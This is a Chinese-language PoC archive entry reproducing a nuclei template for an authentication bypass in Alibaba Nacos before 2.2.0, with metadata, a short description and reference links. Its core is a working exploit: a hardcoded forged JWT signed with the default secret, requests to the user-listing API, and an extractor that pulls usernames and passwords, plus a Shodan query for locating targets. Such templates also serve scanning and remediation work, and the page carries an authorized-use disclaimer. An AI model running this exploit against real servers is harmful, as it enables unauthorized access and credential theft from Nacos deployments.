---
title: 'nacos-authentication-bypass: Nacos < 2.2.0 - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: alibaba
product: nacos
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/nacos-authentication-bypass.yaml
biupoc_url: https://poc.biu.life/ti/giLP0n02ceJI9cCBc26Ou8VJ3uJzSXfQcMupcbn0gcBGOjhUuJRly17WSU3uZN4lHOwW38I10RLZGnobNsxrWHtvcQZ8HBHXaUc
references:
- https://github.com/Esonhugh/public-nuclei-template/blob/Skyworship/nacos-bypass-authentication.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2021-29441
- https://securitylab.github.com/advisories/GHSL-2020-325_326-nacos/
- https://github.com/alibaba/nacos/issues/4701
- https://github.com/advisories/GHSA-36hp-jr8h-556f
- https://www.acunetix.com/vulnerabilities/web/alibaba-nacos-authentication-bypass-cve-2021-29441/
- https://github.com/Whoopsunix/nacosScan
- https://www.tenable.com/plugins/nessus/154416
- https://pentest-tools.com/vulnerabilities-exploits/nacos-141-authentication-bypass_23027
- https://www.cnblogs.com/Hi-blog/p/nacos-authentication-bypass.html
---

# nacos-authentication-bypass: Nacos < 2.2.0 - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/giLP0n02ceJI9cCBc26Ou8VJ3uJzSXfQcMupcbn0gcBGOjhUuJRly17WSU3uZN4lHOwW38I10RLZGnobNsxrWHtvcQZ8HBHXaUc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nacos
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The authentication function of Nacos is can be bypass through default JWT secret.

## PoC

```yaml
id: nacos-authentication-bypass

info:
  name: Nacos < 2.2.0 - Authentication Bypass
  author: Esonhugh
  severity: critical
  description: |
    The authentication function of Nacos is can be bypass through default JWT secret.
  remediation: Change value of jwt secret in the configurations
  reference:
    - https://github.com/alibaba/nacos/issues/10060
    - https://avd.aliyun.com/detail?id=AVD-2023-1655789
    - https://nacos.io/zh-cn/docs/auth.html
  classification:
    cpe: cpe:2.3:a:alibaba:nacos:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    shodan-query: title:"Nacos"
    product: nacos
    vendor: alibaba
  tags: auth-bypass,nacos,misconfig,jwt,vuln

variables:
  token: eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJuYWNvcyIsImV4cCI6OTk5OTk5OTk5OTl9.-isk56R8NfioHVYmpj4oz92nUteNBCN3HRd0-Hfk76g

http:
  - method: GET
    path:
      - "{{BaseURL}}/nacos/v1/auth/users?pageNo=1&pageSize=10&accessToken={{token}}"
      - "{{BaseURL}}/v1/auth/users?pageNo=1&pageSize=10&accessToken={{token}}"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"username":'
          - '"password":'
        condition: and

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200

    extractors:
      - type: json
        part: body
        name: extracted-credentials
        json:
          - ".pageItems[]"
# digest: 4a0a0047304502202fd1a66a3ce71e3c7f72c12fa21cde38215015bf2ae2d35c5212bea30f8f76fe022100ff460db916d7adadf1deea98132543db50bcd244ecb5cc4c5966191196a421dd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nacos-authentication-bypass-nacos-2-2-0-authentication-bypass.yaml`](../../pocs/2025/2025_nacos-authentication-bypass-nacos-2-2-0-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/nacos-authentication-bypass.yaml
- https://github.com/Esonhugh/public-nuclei-template/blob/Skyworship/nacos-bypass-authentication.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2021-29441
- https://securitylab.github.com/advisories/GHSL-2020-325_326-nacos/
- https://github.com/alibaba/nacos/issues/4701
- https://github.com/advisories/GHSA-36hp-jr8h-556f
- https://www.acunetix.com/vulnerabilities/web/alibaba-nacos-authentication-bypass-cve-2021-29441/
- https://github.com/Whoopsunix/nacosScan
- https://www.tenable.com/plugins/nessus/154416
- https://pentest-tools.com/vulnerabilities-exploits/nacos-141-authentication-bypass_23027
- https://www.cnblogs.com/Hi-blog/p/nacos-authentication-bypass.html
